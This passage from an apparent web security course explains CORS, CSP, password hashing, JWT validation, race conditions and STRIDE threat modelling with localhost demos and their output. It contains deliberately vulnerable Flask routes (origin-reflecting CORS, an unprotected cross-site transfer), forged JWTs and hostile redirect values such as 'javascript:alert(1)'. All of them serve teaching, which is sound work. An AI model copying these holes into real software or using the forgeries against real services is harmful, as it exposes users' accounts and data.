          "type": "p",
          "text": "**CORS** is the most misunderstood item. The same-origin policy stops a page from reading responses from another origin, and CORS headers let your server say which origins may. It protects users' browsers, not your server: `curl` ignores it, and a simple cross-site `POST` is still sent and processed, which is why CSRF defences are separate. The classic misconfiguration copies the request's `Origin` into `Access-Control-Allow-Origin` while sending `Access-Control-Allow-Credentials: true`, so any website can read authenticated responses. Use an explicit allowlist of exact origins and `Vary: Origin`."
        },
        {
          "type": "code",
          "lang": "python",
          "caption": "headers_app.py. Cookie flags, a reflecting CORS route and an allowlisted one, a cross-site POST route with and without an origin check, and a page with a per-response CSP nonce. Needs only Flask.",
          "source": "import secrets\n\nfrom flask import Flask, g, jsonify, make_response, request\n\napp = Flask(__name__)\nALLOWED_ORIGINS = {\"https://app.example.com\"}\n\n\n@app.get(\"/login\")\ndef login():\n    resp = make_response(jsonify(ok=True))\n    resp.set_cookie(\"__Host-sid\", secrets.token_hex(8), path=\"/\", secure=True,\n                    httponly=True, samesite=\"Lax\", max_age=3600)\n    return resp\n\n\n@app.get(\"/api/me-reflect\")\ndef me_reflect():\n    resp = jsonify(email=\"ada@acme.example\")\n    origin = request.headers.get(\"Origin\")\n    if origin:\n        resp.headers[\"Access-Control-Allow-Origin\"] = origin\n    resp.headers[\"Access-Control-Allow-Credentials\"] = \"true\"\n    return resp\n\n\n@app.get(\"/api/me-allowlist\")\ndef me_allowlist():\n    resp = jsonify(email=\"ada@acme.example\")\n    origin = request.headers.get(\"Origin\")\n    if origin in ALLOWED_ORIGINS:\n        resp.headers[\"Access-Control-Allow-Origin\"] = origin\n        resp.headers[\"Access-Control-Allow-Credentials\"] = \"true\"\n    resp.headers[\"Vary\"] = \"Origin\"\n    return resp\n\n\n@app.post(\"/transfer-unprotected\")\ndef transfer_unprotected():\n    return jsonify(moved=True)\n\n\n@app.post(\"/transfer\")\ndef transfer():\n    site = request.headers.get(\"Sec-Fetch-Site\")\n    origin = request.headers.get(\"Origin\")\n    same_origin = site in (None, \"same-origin\", \"none\") and origin in (None, \"https://app.example.com\")\n    if not same_origin:\n        return jsonify(error=\"cross-site request refused\"), 403\n    return jsonify(moved=True)\n\n\n@app.before_request\ndef make_nonce():\n    g.nonce = secrets.token_urlsafe(16)\n\n\n@app.get(\"/page\")\ndef page():\n    html = f'<h1>hi</h1><script nonce=\"{g.nonce}\">console.log(\"allowed\")</script>'\n    resp = make_response(html)\n    resp.headers[\"Content-Security-Policy\"] = (\n        f\"script-src 'nonce-{g.nonce}' 'strict-dynamic'; object-src 'none'; base-uri 'none'\"\n    )\n    resp.headers[\"Strict-Transport-Security\"] = \"max-age=31536000\"\n    resp.headers[\"X-Content-Type-Options\"] = \"nosniff\"\n    resp.headers[\"Cache-Control\"] = \"private, no-store\"\n    return resp"
        },
        {
          "type": "code",
          "lang": "bash",
          "caption": "demos/06-headers.sh. curl stands in for the browser, so the Origin and Sec-Fetch-Site headers are sent by hand; a real browser sets Sec-Fetch-Site itself and a page script cannot change it.",
          "source": "flask --app headers_app run --port 5191 >/dev/null 2>&1 &\nsleep 1.5\nB=http://127.0.0.1:5191\necho '--- cookie attributes'\ncurl -s -D - -o /dev/null $B/login | grep -i '^set-cookie'\necho '--- CORS reflecting any origin, with credentials'\ncurl -s -D - -o /dev/null -H 'Origin: https://evil.example' $B/api/me-reflect | grep -i '^access-control'\necho '--- CORS allowlist, hostile origin'\ncurl -s -D - -o /dev/null -H 'Origin: https://evil.example' $B/api/me-allowlist | grep -iE '^(access-control|vary)' || echo '(no CORS headers sent)'\necho '--- CORS allowlist, real origin'\ncurl -s -D - -o /dev/null -H 'Origin: https://app.example.com' $B/api/me-allowlist | grep -iE '^(access-control|vary)'\necho '--- cross-site POST, no defence'\ncurl -s -X POST -H 'Origin: https://evil.example' -H 'Sec-Fetch-Site: cross-site' $B/transfer-unprotected\necho '--- cross-site POST, Origin and Fetch Metadata check'\ncurl -s -X POST -H 'Origin: https://evil.example' -H 'Sec-Fetch-Site: cross-site' $B/transfer\necho '--- same-origin POST, same check'\ncurl -s -X POST -H 'Origin: https://app.example.com' -H 'Sec-Fetch-Site: same-origin' $B/transfer\necho '--- page headers, two requests (nonce must differ)'\ncurl -s -D - $B/page | grep -iE '^(content-security|strict-transport|x-content|cache-control)|<script'\ncurl -s -D - $B/page | grep -iE '^content-security'\nkill %1"
        },
        {
          "type": "code",
          "lang": "text",
          "caption": "Real output. Cookie attributes first, then the reflecting CORS route echoing the hostile origin with credentials, then the allowlist route sending nothing for the hostile origin. The unprotected transfer succeeds from a cross-site context, the checked one returns 403. The two CSP headers carry different nonces (random per run).",
          "source": "--- cookie attributes\nSet-Cookie: __Host-sid=947ca9bb16e0655a; Expires=Sun, 20 Dec 2026 10:48:35 GMT; Max-Age=3600; Secure; HttpOnly; Path=/; SameSite=Lax\r\n--- CORS reflecting any origin, with credentials\nAccess-Control-Allow-Origin: https://evil.example\r\nAccess-Control-Allow-Credentials: true\r\n--- CORS allowlist, hostile origin\nVary: Origin\r\n--- CORS allowlist, real origin\nAccess-Control-Allow-Origin: https://app.example.com\r\nAccess-Control-Allow-Credentials: true\r\nVary: Origin\r\n--- cross-site POST, no defence\n{\"moved\":true}\n--- cross-site POST, Origin and Fetch Metadata check\n{\"error\":\"cross-site request refused\"}\n--- same-origin POST, same check\n{\"moved\":true}\n--- page headers, two requests (nonce must differ)\nContent-Security-Policy: script-src 'nonce-f9UgBhLLEuS_oR7xpScTtQ' 'strict-dynamic'; object-src 'none'; base-uri 'none'\r\nStrict-Transport-Security: max-age=31536000\r\nX-Content-Type-Options: nosniff\r\nCache-Control: private, no-store\r\n<h1>hi</h1><script nonce=\"f9UgBhLLEuS_oR7xpScTtQ\">console.log(\"allowed\")</script>\nContent-Security-Policy: script-src 'nonce-1fz9WETdW-j3rocH3XG9AQ' 'strict-dynamic'; object-src 'none'; base-uri 'none'"
        },
        {
          "type": "p",
          "text": "A **Content-Security-Policy** tells the browser which scripts it may run. MDN recommends a strict policy built on nonces instead of host allowlists, which drift and often allow unsafe domains: the server generates an unguessable value per response, puts it in `script-src`, and puts the same value in the `nonce` attribute of the scripts it intends to run. Injected markup lacks the nonce and does not execute. `'strict-dynamic'` lets a trusted script load others, and `object-src 'none'` and `base-uri 'none'` close bypass routes. Roll out with `Content-Security-Policy-Report-Only`, then enforce. Nonce pages should not sit in a shared cache, so the demo sends `Cache-Control: private, no-store`."
        },
        {
          "type": "p",
          "text": "**HSTS** (`Strict-Transport-Security: max-age=...`) tells browsers to use HTTPS only for your domain, defeating downgrade attacks on later visits. Add `includeSubDomains` only when every subdomain serves HTTPS, and think hard before preload because removal is slow."
        },
        {
          "type": "callout",
          "tone": "note",
          "title": "What was not run here",
          "text": "This section uses curl to send the headers a browser would send. Real SameSite handling, CSP enforcement and CORS blocking happen inside a browser and were not exercised. Verify them in developer tools: the Network panel shows blocked cross-origin reads and the Console reports CSP violations."
        }
      ]
    },
    {
      "id": "passwords",
      "title": "Passwords, hashing and credential stuffing",
      "blocks": [
        {
          "type": "p",
          "text": "A password database will eventually leak, so the question is what the attacker holds afterwards. A fast hash such as SHA-256, even salted, lets one machine try millions of guesses a second. A salt only prevents precomputed tables. A password hash is deliberately slow and, for Argon2 and scrypt, memory-hard. Use Argon2id first, with bcrypt or scrypt as acceptable alternatives, each with a unique random salt embedded in the stored string."
        },
        {
          "type": "p",
          "text": "The OWASP Password Storage cheat sheet gives minimums. Argon2id: at least 19 MiB of memory, 2 iterations and 1 lane, with trade-offs such as 46 MiB and 1 iteration. bcrypt: work factor at least 10, with its usual 72-byte input limit. scrypt: N of 2^17, r of 8, p of 1. The parameters live inside the hash string, so you can raise them later and re-hash at the user's next successful login, when you briefly hold the plaintext."
        },
        {
          "type": "code",
          "lang": "python",
          "caption": "password_demo.py. A hash created with weaker parameters, a verify, a needs-rehash check, then a timing comparison of Argon2id against raw SHA-256.",
          "source": "import hashlib\nimport time\n\nfrom argon2 import PasswordHasher\nfrom argon2.exceptions import VerifyMismatchError\n\nold = PasswordHasher(time_cost=1, memory_cost=8192, parallelism=1)\ncurrent = PasswordHasher(time_cost=2, memory_cost=19456, parallelism=1)\n\nstored = old.hash(\"correct horse battery staple\")\nprint(\"stored hash   :\", stored[:48] + \"...\")\nprint(\"parameters    : read from the string itself (m=memory KiB, t=iterations, p=lanes)\")\n\ntry:\n    current.verify(stored, \"wrong password\")\nexcept VerifyMismatchError:\n    print(\"wrong password: VerifyMismatchError\")\n\nprint(\"verify ok     :\", current.verify(stored, \"correct horse battery staple\"))\nprint(\"needs rehash  :\", current.check_needs_rehash(stored), \"(stored with weaker parameters than current)\")\n\nupgraded = current.hash(\"correct horse battery staple\")\nprint(\"after rehash  :\", current.check_needs_rehash(upgraded))\n\nstart = time.perf_counter()\nfor _ in range(5):\n    current.hash(\"correct horse battery staple\")\nper_hash_ms = (time.perf_counter() - start) / 5 * 1000\nprint(f\"argon2id m=19456,t=2,p=1: {per_hash_ms:.0f} ms per hash (this machine)\")\n\nstart = time.perf_counter()\nn = 0\nwhile time.perf_counter() - start < 1.0:\n    hashlib.sha256(b\"correct horse battery staple\").digest()\n    n += 1\nprint(f\"sha256 on one CPU core  : {n:,} guesses in 1 s (this machine)\")"
        },
        {
          "type": "code",
          "lang": "bash",
          "caption": "demos/07-passwords.sh",
          "source": "python -u password_demo.py"
        },
        {
          "type": "code",
          "lang": "text",
          "caption": "Real output. The hash prefix shows the algorithm and parameters; the salt after it is random per run. The two timing lines are machine-dependent and change between runs.",
          "source": "stored hash   : $argon2id$v=19$m=8192,t=1,p=1$3jpBb62Z1uS7i4llFj...\nparameters    : read from the string itself (m=memory KiB, t=iterations, p=lanes)\nwrong password: VerifyMismatchError\nverify ok     : True\nneeds rehash  : True (stored with weaker parameters than current)\nafter rehash  : False\nargon2id m=19456,t=2,p=1: 27 ms per hash (this machine)\nsha256 on one CPU core  : 1,320,149 guesses in 1 s (this machine)"
        },
        {
          "type": "callout",
          "tone": "example",
          "title": "Worked example: the cost ratio and the capacity bill",
          "text": "From the output above, SHA-256 ran 1,320,149 guesses in a second on one core, and one Argon2id hash at the OWASP minimum took 27 ms, about 1000 / 27 = 37 hashes a second. The ratio is 1,320,149 / 37, roughly 36,000 times fewer guesses per core for the attacker. The defender pays too: at 19 MiB per hash, 100 simultaneous logins need 100 x 19 = 1,900 MiB, about 1.9 GiB, and one core serves about 37 logins a second. Size the login service for that and rate-limit the endpoint, or the hash becomes a denial-of-service lever."
        },
        {
          "type": "p",
          "text": "Good hashing does nothing against a live attack through your login endpoint. **Credential stuffing** replays email and password pairs leaked elsewhere: many accounts, one or two tries each, thousands of source addresses, a small fraction succeeding. Per-account lockout barely triggers, and a hard lockout hands attackers a denial-of-service against any victim. The strongest control is multi-factor authentication, ideally passkeys or app codes. Around it, layer limits keyed on different things: account with progressive delay, IP and subnet, device, and a global failure rate that catches attacks staying under every per-key limit. Check new passwords against breached lists, return the same message and timing for unknown users and wrong passwords, and apply the same limits to reset and signup."
        }
      ]
    },
    {
      "id": "tokens",
      "title": "Sessions, JWTs and OAuth login",
      "blocks": [
        {
          "type": "p",
          "text": "The safest default for a first-party web app is a server-side session: a random identifier in an `HttpOnly`, `Secure`, `SameSite` cookie, with the record in Redis or the database. Logout, a password change and an administrator disabling an account all take effect at once because you delete the record. Rotate the identifier at login so a pre-login identifier cannot be fixed on the victim."
        },
        {
          "type": "p",
          "text": "A JWT is a signed, self-contained token, useful when many services must verify it without a lookup. The cost is revocation: a signed token stays valid until it expires. Keep access tokens short-lived and pair them with a server-side refresh token that rotates on use. A token in script-readable storage such as `localStorage` is exposed to any XSS bug, while one the page attaches by script is not an ambient credential and so is not exposed to CSRF."
        },
        {
          "type": "p",
          "text": "The token is attacker input until verified. RFC 8725, the JWT best-current-practice document, says libraries must let the caller specify allowed algorithms, each key should be used with one algorithm, the receiver must validate issuer and reject a token whose audience does not include it, and `jku` and `x5u` headers must not be followed blindly because they enable SSRF. Section 2.1 describes the RS256 to HS256 key-confusion attack. The demo mints a genuine token from a simulated identity provider and tries each classic forgery against a correctly configured verifier."
        },
        {
          "type": "code",
          "lang": "python",
          "caption": "jwt_demo.py. One RSA key pair plays the identity provider. verify() pins RS256, the issuer and the audience. The second half checks a post-login redirect target and computes a PKCE challenge.",
          "source": "import base64\nimport hashlib\nimport time\nfrom urllib.parse import urljoin, urlparse\n\nimport jwt\nfrom cryptography.hazmat.primitives import serialization\nfrom cryptography.hazmat.primitives.asymmetric import rsa\n\nISSUER, AUDIENCE = \"https://idp.example.com\", \"task-api\"\nidp_key = rsa.generate_private_key(public_exponent=65537, key_size=2048)\npublic_pem = idp_key.public_key().public_bytes(\n    serialization.Encoding.PEM, serialization.PublicFormat.SubjectPublicKeyInfo\n)\nnow = int(time.time())\nclaims = {\"sub\": \"alice\", \"role\": \"member\", \"iss\": ISSUER, \"aud\": AUDIENCE, \"exp\": now + 300}\ngood = jwt.encode(claims, idp_key, algorithm=\"RS256\")\n\n\ndef verify(token):\n    return jwt.decode(token, public_pem, algorithms=[\"RS256\"], issuer=ISSUER, audience=AUDIENCE)\n\n\ndef attempt(label, token):\n    try:\n        print(f\"{label:34}-> accepted: {verify(token)['role']}\")\n    except jwt.PyJWTError as e:\n        print(f\"{label:34}-> {type(e).__name__}\")\n\n\nforged_claims = {**claims, \"role\": \"admin\", \"exp\": now + 10**9}\nunsigned = jwt.encode(forged_claims, key=None, algorithm=\"none\")\nprint(\"decode() without verification   -> role:\", jwt.decode(unsigned, options={\"verify_signature\": False})[\"role\"])\n\nattempt(\"genuine token\", good)\nattempt(\"unsigned (alg none), role=admin\", unsigned)\nattempt(\"signed by attacker's own key\", jwt.encode(claims, rsa.generate_private_key(65537, 2048), algorithm=\"RS256\"))\nattempt(\"wrong audience\", jwt.encode({**claims, \"aud\": \"billing-api\"}, idp_key, algorithm=\"RS256\"))\nattempt(\"expired\", jwt.encode({**claims, \"exp\": now - 60}, idp_key, algorithm=\"RS256\"))\nattempt(\"wrong issuer\", jwt.encode({**claims, \"iss\": \"https://evil.example\"}, idp_key, algorithm=\"RS256\"))\n\ntry:\n    jwt.encode(claims, public_pem, algorithm=\"HS256\")\nexcept jwt.PyJWTError as e:\n    print(\"RSA public key as HMAC secret   ->\", type(e).__name__)\n\nAPP_ORIGIN = \"https://app.example.com\"\n\n\ndef safe_next(value):\n    if \"\\\\\" in value or any(ord(c) < 0x20 for c in value):\n        return \"/\"\n    target = urlparse(urljoin(APP_ORIGIN + \"/\", value))\n    return target.path if f\"{target.scheme}://{target.netloc}\" == APP_ORIGIN else \"/\"\n\n\nfor candidate in [\"/dashboard\", \"//evil.example/x\", \"/\\\\evil.example/x\", \"https://evil.example/\", \"javascript:alert(1)\"]:\n    print(f\"next={candidate!r:24} startswith('/')={candidate.startswith('/')!s:5} parsed -> {safe_next(candidate)}\")\n\nverifier = \"dBjftJeZ4CVP-mB92K27uhbUJU1p1r_wW1gFWFOEjXk\"\nchallenge = base64.urlsafe_b64encode(hashlib.sha256(verifier.encode()).digest()).rstrip(b\"=\").decode()\nprint(\"PKCE S256 challenge (RFC 7636 Appendix B vector):\", challenge)"
        },
        {
          "type": "code",
          "lang": "bash",
          "caption": "demos/08-tokens.sh",
          "source": "python -u jwt_demo.py"
        },
        {
          "type": "code",
          "lang": "text",
          "caption": "Real output. The first line shows that reading claims without verifying them accepts an unsigned admin token. Every forgery then fails against the real verifier with a specific exception. The redirect lines show that a prefix check on a slash accepts hostile values the parsed check rejects. The last line matches the PKCE example in RFC 7636 Appendix B.",
          "source": "decode() without verification   -> role: admin\ngenuine token                     -> accepted: member\nunsigned (alg none), role=admin   -> InvalidAlgorithmError\nsigned by attacker's own key      -> InvalidSignatureError\nwrong audience                    -> InvalidAudienceError\nexpired                           -> ExpiredSignatureError\nwrong issuer                      -> InvalidIssuerError\nRSA public key as HMAC secret   -> InvalidKeyError\nnext='/dashboard'             startswith('/')=True  parsed -> /dashboard\nnext='//evil.example/x'       startswith('/')=True  parsed -> /\nnext='/\\\\evil.example/x'      startswith('/')=True  parsed -> /\nnext='https://evil.example/'  startswith('/')=False parsed -> /\nnext='javascript:alert(1)'    startswith('/')=False parsed -> /\nPKCE S256 challenge (RFC 7636 Appendix B vector): E9Melhoa2OwvFrEMTJguCHaoeK1t8URWbuGJSstw-cM"
        },
        {
          "type": "p",
          "text": "PyJWT 2.15.1 also refused to sign with an RSA public key as an HMAC secret, but only because you did not hand it a permissive algorithm list. You choose the algorithm and the key, the token only supplies claims. The redirect lines show why a prefix check on a slash is not enough: `//evil.example` and a backslash form both pass it, and browsers send both to another host."
        },
        {
          "type": "p",
          "text": "OpenID Connect login with the authorization code flow has four places to go wrong. The `state` parameter, bound to the user's session and checked on return, defends against login CSRF. PKCE binds the code to the client that started the flow; RFC 9700 says public clients must use it, recommends it for confidential clients too, and names S256 as the method. The redirect URI must match registered values by exact string comparison, no wildcards. And the ID token is a JWT: validate issuer, audience equal to your client id, expiry and the `nonce` you sent. Link accounts on issuer plus subject, trusting an email only when marked verified. RFC 9700 also says clients should not use the implicit grant."
        }
      ]
    },
    {
      "id": "races",
      "title": "Race conditions and check-then-act bugs",
      "blocks": [
        {
          "type": "p",
          "text": "A single-use coupon redeemed forty times in one second is a security bug and a money bug. The handler read the coupon, saw it unused, applied the discount, then marked it used; forty concurrent requests all read 'unused' before any wrote. It is a time-of-check to time-of-use race, and the same shape produces double-spend, duplicate refunds and exceeded quotas. Ordinary tests send one request at a time and never find it."
        },
        {
          "type": "p",
          "text": "PortSwigger's research on limit-overrun races calls the gap between check and update the race window, and describes a single-packet attack that sends many HTTP/2 requests in one TCP packet to remove network jitter. Their mitigation is the one that works: make state changes atomic using the datastore's concurrency features, with unique constraints as defence in depth."
        },
        {
          "type": "code",
          "lang": "python",
          "caption": "race_demo.py. Twenty threads race a check-then-act handler. A sleep stands in for the real gap, such as pricing logic or a call to another service. The second handler checks and sets under a lock.",
          "source": "import threading\nimport time\n\nBURST = 20\n\n\ndef run_burst(handler):\n    state = {\"used\": False, \"wins\": 0}\n    lock = threading.Lock()\n    threads = [threading.Thread(target=handler, args=(state, lock)) for _ in range(BURST)]\n    for t in threads:\n        t.start()\n    for t in threads:\n        t.join()\n    return state[\"wins\"]\n\n\ndef check_then_act(state, lock):\n    if not state[\"used\"]:\n        time.sleep(0.01)\n        state[\"used\"] = True\n        state[\"wins\"] += 1\n\n\ndef claim_atomically(state, lock):\n    with lock:\n        if not state[\"used\"]:\n            state[\"used\"] = True\n            state[\"wins\"] += 1\n\n\nprint(f\"{BURST} parallel redemptions, check-then-act : {run_burst(check_then_act)} succeeded\")\nprint(f\"{BURST} parallel redemptions, atomic claim   : {run_burst(claim_atomically)} succeeded\")"
        },
        {
          "type": "code",
          "lang": "bash",
          "caption": "demos/09-race.sh",
          "source": "python -u race_demo.py"
        },
        {
          "type": "code",
          "lang": "text",
          "caption": "Real output. Twenty out of twenty succeeded without the lock. The count for the check-then-act case is usually 20 here, but any value above 1 shows the bug.",
          "source": "20 parallel redemptions, check-then-act : 20 succeeded\n20 parallel redemptions, atomic claim   : 1 succeeded"
        },
        {
          "type": "p",
          "text": "A lock inside one process fixes this demo, and that is the trap: it breaks with two instances, as Lab 3 shows. The durable options are database-level: a conditional `UPDATE ... WHERE redeemed_at IS NULL` and a check of the row count, `SELECT ... FOR UPDATE` in a transaction, a unique constraint, or serializable isolation with retries. For money, add an idempotency key, and make webhook handlers insert the event identifier under a unique constraint in the same transaction as the effect."
        },
        {
          "type": "callout",
          "tone": "example",
          "title": "Worked example: how much a read-modify-write loses",
          "text": "An account holds 100 and twenty withdrawals of 10 arrive together. Each reads 100, passes the check, and writes back 90. Twenty succeed and pay out 20 x 10 = 200, yet the balance fell by 10. The atomic `UPDATE accounts SET balance = balance - 10 WHERE id = 1 AND balance >= 10` lets exactly 100 / 10 = 10 succeed. Lab 3 runs both."
        },
        {
          "type": "callout",
          "tone": "practice",
          "title": "Practice: test with a burst",
          "text": "A concurrency regression test fires a burst of parallel requests and asserts exactly one succeeded, as Lab 3 does. In manual review, Burp's Turbo Intruder uses the single-packet technique PortSwigger describes. Neither needs production traffic, and both belong in CI for any endpoint that enforces a limit."
        }
      ]
    },
    {
      "id": "threat-modeling",
      "title": "Threat modeling with STRIDE",
      "blocks": [
        {
          "type": "p",
          "text": "Threat modeling is deciding what could go wrong before you build, while changing the design is cheap. In an hour with the people who built the feature, draw the data flow: browser, API, database, queue, worker, and any external party as a box outside your control. Then draw the trust boundaries. Each boundary and component is a place to ask what an attacker could do."
        },
        {
          "type": "p",
          "text": "**STRIDE** is a checklist for asking it: Spoofing, Tampering, Repudiation, Information disclosure, Denial of service, Elevation of privilege. Take webhook delivery to customer-provided URLs. Spoofing: can a receiver tell our call from a forged one, answered by an HMAC over a timestamp and body with a short replay window. Elevation of privilege: can a customer point our worker at an internal address, which is SSRF. Denial of service: can a slow receiver stall the queue, answered by timeouts and per-tenant concurrency caps. Repudiation: can we prove who changed the URL, answered by an audit row with actor, time and previous value."
        },
        {
          "type": "p",
          "text": "A question that shortcuts a lot of analysis: what is the worst thing an authenticated user could do with this feature. Rank threats by likelihood and impact on a coarse scale, weighted by exposure: an unauthenticated internet-facing path outranks something needing a privileged insider. Prefer mitigations that remove a whole class, such as one egress proxy, over one-off fixes. Keep the model in the repository so changes go through review, and write accepted risks down with an owner and review date."
        },
        {
          "type": "code",
          "lang": "yaml",
          "caption": "threats.yaml. A model small enough to live in the repository next to the code, reviewed in pull requests. Each threat has a STRIDE category, likelihood and impact from 1 to 5, a mitigation and an owner.",
          "source": "feature: webhook delivery to customer-provided URLs\nboundaries:\n  - internet -> api\n  - worker -> customer endpoint\n  - worker -> cloud metadata service\nthreats:\n  - id: T1\n    stride: Elevation of privilege\n    what: Customer sets the webhook URL to an internal address or the metadata service (SSRF)\n    likelihood: 4\n    impact: 5\n    mitigation: Egress proxy that denies private and link-local ranges; worker role with no permissions; IMDSv2 required\n    owner: platform\n  - id: T2\n    stride: Spoofing\n    what: Receiver cannot tell our call from an attacker's forged call\n    likelihood: 3\n    impact: 3\n    mitigation: HMAC signature over timestamp and body; 5 minute replay window\n    owner: payments\n  - id: T3\n    stride: Denial of service\n    what: Slow receiver holds worker connections open and stalls the queue\n    likelihood: 4\n    impact: 3\n    mitigation: 5 s connect and read timeouts, per-tenant concurrency cap, response size cap\n    owner: payments\n  - id: T4\n    stride: Information disclosure\n    what: Delivery logs store full payloads containing personal data\n    likelihood: 3\n    impact: 4\n    mitigation: Log metadata only; payload bodies retained 7 days, encrypted\n    owner: data\n  - id: T5\n    stride: Repudiation\n    what: Customer denies changing the webhook URL after an incident\n    likelihood: 2\n    impact: 3\n    mitigation: Audit log row for every URL change with actor, time and old value\n    owner: platform\n  - id: T6\n    stride: Tampering\n    what: Attacker with a stolen API key edits another tenant's webhook (IDOR)\n    likelihood: 3\n    impact: 5\n    mitigation: Tenant-scoped queries plus row-level security; cross-tenant test per route\n    owner: platform"
        },
        {
          "type": "code",
          "lang": "python",
          "caption": "rank_threats.py. Sorts by likelihood times impact so the list becomes a backlog.",
          "source": "import yaml\n\nwith open(\"threats.yaml\") as f:\n    model = yaml.safe_load(f)\n\nrows = sorted(model[\"threats\"], key=lambda t: t[\"likelihood\"] * t[\"impact\"], reverse=True)\nprint(f\"{model['feature']}\")\nprint(f\"{'id':3} {'score':5} {'STRIDE':24} owner     mitigation\")\nfor t in rows:\n    score = t[\"likelihood\"] * t[\"impact\"]\n    print(f\"{t['id']:3} {score:>2}={t['likelihood']}x{t['impact']} {t['stride']:24} {t['owner']:9} {t['mitigation'][:48]}...\")"
        },
        {
          "type": "code",
          "lang": "bash",
          "caption": "demos/10-threats.sh",
          "source": "python -u rank_threats.py"
        },
        {
          "type": "code",
          "lang": "text",
          "caption": "Real output. SSRF (4 x 5 = 20) tops the list and the cross-tenant edit (3 x 5 = 15) is second. The two 12s tie, so use exposure to break the tie.",
          "source": "webhook delivery to customer-provided URLs\nid  score STRIDE                   owner     mitigation\nT1  20=4x5 Elevation of privilege   platform  Egress proxy that denies private and link-local ...\nT6  15=3x5 Tampering                platform  Tenant-scoped queries plus row-level security; c...\nT3  12=4x3 Denial of service        payments  5 s connect and read timeouts, per-tenant concur...\nT4  12=3x4 Information disclosure   data      Log metadata only; payload bodies retained 7 day...\nT2   9=3x3 Spoofing                 payments  HMAC signature over timestamp and body; 5 minute...\nT5   6=2x3 Repudiation              platform  Audit log row for every URL change with actor, t..."
        }
      ]
    },
    {
      "id": "tooling",
      "title": "Tooling, vulnerable components and misconfiguration",
      "blocks": [
        {
          "type": "p",
          "text": "Three kinds of scanners cover different ground, and none knows your authorization model. **SAST** reads source and finds pattern-level bugs: string-built SQL, `shell=True`, unsafe YAML loading, hard-coded secrets. **DAST** probes the running application from outside and finds reproducible issues such as missing headers and verbose errors, but only on paths it can reach and authenticate to. **SCA** matches your lockfile against known vulnerable versions, which is cheap, with reachability usually unclear."
        },
        {
          "type": "p",
          "text": "Run SCA and fast SAST on every pull request, failing only on new high-severity findings so the team is not buried, and a DAST baseline against staging on a schedule. Per its documentation, the ZAP baseline scan runs the spider for one minute by default, waits for passive rules and performs no attacks; exit codes are 0 for success, 1 for any failing rule, 2 for warnings only and 3 for other errors, and a config file sets each rule to warn, fail, info or ignore. A full or active scan sends attack payloads and can change data, so point it only at disposable environments with seeded data. The baseline scan was not run for this guide."
        },
        {
          "type": "code",
          "lang": "bash",
          "caption": "demos/11-tooling.sh. bandit reads the demo scripts from earlier sections; pip-audit reads a requirements file pinned to deliberately old versions (old-requirements.txt: flask==2.2.0, werkzeug==2.2.2, pyyaml==5.3.1). The audit needs network access to the vulnerability database.",
          "source": "echo '--- SAST: bandit on the demo scripts'\nbandit -q -f custom --msg-template '{relpath}:{line}  {test_id} {severity}/{confidence}  {msg}' injection_demo.py data_demo.py\necho\necho '--- SCA: pip-audit against deliberately old pins'\npip-audit -r old-requirements.txt --no-deps --disable-pip 2>/dev/null | awk '!seen[$0]++' | head -12"
        },
        {
          "type": "code",
          "lang": "text",
          "caption": "Real output (bandit 1.9.4, pip-audit 2.10.1). Findings from pip-audit reflect the vulnerability database at the moment it ran, so identifiers and counts change over time. The B608 hit on line 40 is the allowlisted ORDER BY query, which is a false positive: the interpolated value can only be one of two constants.",
          "source": "--- SAST: bandit on the demo scripts\ndata_demo.py:23  B506 MEDIUM/HIGH  Use of unsafe yaml load. Allows instantiation of arbitrary objects. Consider yaml.safe_load().\ninjection_demo.py:2  B404 LOW/HIGH  Consider possible security implications associated with the subprocess module.\ninjection_demo.py:16  B608 MEDIUM/LOW  Possible SQL injection vector through string-based query construction.\ninjection_demo.py:40  B608 MEDIUM/MEDIUM  Possible SQL injection vector through string-based query construction.\ninjection_demo.py:51  B602 HIGH/HIGH  subprocess call with shell=True identified, security issue.\ninjection_demo.py:53  B607 LOW/HIGH  Starting a process with a partial executable path\ninjection_demo.py:53  B603 LOW/HIGH  subprocess call - check for execution of untrusted input.\ninjection_demo.py:56  B105 LOW/MEDIUM  Possible hardcoded password: 'lab-only-secret'\n\n--- SCA: pip-audit against deliberately old pins\nName     Version ID              Fix Versions\n-------- ------- --------------- ------------\nflask    2.2.0   PYSEC-2023-62   2.2.5,2.3.2\nflask    2.2.0   PYSEC-2026-2151 3.1.3\nwerkzeug 2.2.2   PYSEC-2023-57   2.2.3\nwerkzeug 2.2.2   PYSEC-2023-58   2.2.3\nwerkzeug 2.2.2   PYSEC-2023-221  2.3.8,3.0.1\nwerkzeug 2.2.2   PYSEC-2026-2043 3.0.3\nwerkzeug 2.2.2   PYSEC-2026-2045 3.0.6\nwerkzeug 2.2.2   PYSEC-2026-1860 3.0.6\nwerkzeug 2.2.2   PYSEC-2026-2046 3.1.4\nwerkzeug 2.2.2   PYSEC-2026-2044 3.1.5"
        },
        {
          "type": "p",
          "text": "Reading the output is the skill. Bandit found the `shell=True` call (high severity, high confidence), the unsafe YAML load and two string-built queries, and flagged a demo secret key. It could not find a missing ownership check, as Lab 1 shows. SCA tells you a version is old, not whether your code calls the vulnerable function. Verify reachability and exposure, then fix, mitigate, or record a time-boxed exception with an owner and review date. Never hide the alert."
        },
        {
          "type": "p",
          "text": "Misconfiguration is the quiet category: debug mode in production, default credentials, public storage buckets, verbose stack traces, permissive CORS, admin interfaces on the internet. The fix is to make secure the default with infrastructure as code, policy checks in CI and a scan that compares what is deployed with what is declared. Add a supply-chain habit: a current lockfile, automated update pull requests, an SCA gate, a defined patch time for critical issues, and fewer dependencies."
        }
      ]
    },
    {
      "id": "lab-1-attack-and-fix-a-task-api",
      "title": "Lab 1: Attack and fix your own task API (IDOR, SQL injection, mass assignment)",
      "blocks": [
        {
          "type": "callout",
          "tone": "practice",
          "title": "Practice: time and prerequisites",
          "text": "About 30 minutes. Python 3.12 with the setup packages. No Docker. Everything runs on 127.0.0.1 against an in-memory SQLite database seeded with two fake tenants."
        },
        {
          "type": "p",
          "text": "Goal: attack a deliberately vulnerable multi-tenant task API with three requests, watch each bug leak or escalate data, then fix the code and write the tests that keep it fixed. You will see IDOR, SQL injection and mass assignment work, a suite fail on the vulnerable code and pass on the fixed code, and a scanner miss the worst bug."
        },
        {
          "type": "list",
          "ordered": true,
          "items": [
            "Create a directory lab1 and save the five listings below. Activate the virtual environment.",
            "Read app_vuln.py and find the three handlers that trust the client before running anything.",
            "Run bash attack.sh: it starts the vulnerable app on port 5192, sends three attacks as Ada (tenant acme) and stops.",
            "Run APP_MODULE=app_vuln pytest -q --tb=no -rf and confirm three tests fail; then run pytest -q --tb=no against the fixed module and confirm six pass.",
            "Compare app_fixed.py with the vulnerable one: scope by tenant, bind parameters, allowlist fields.",
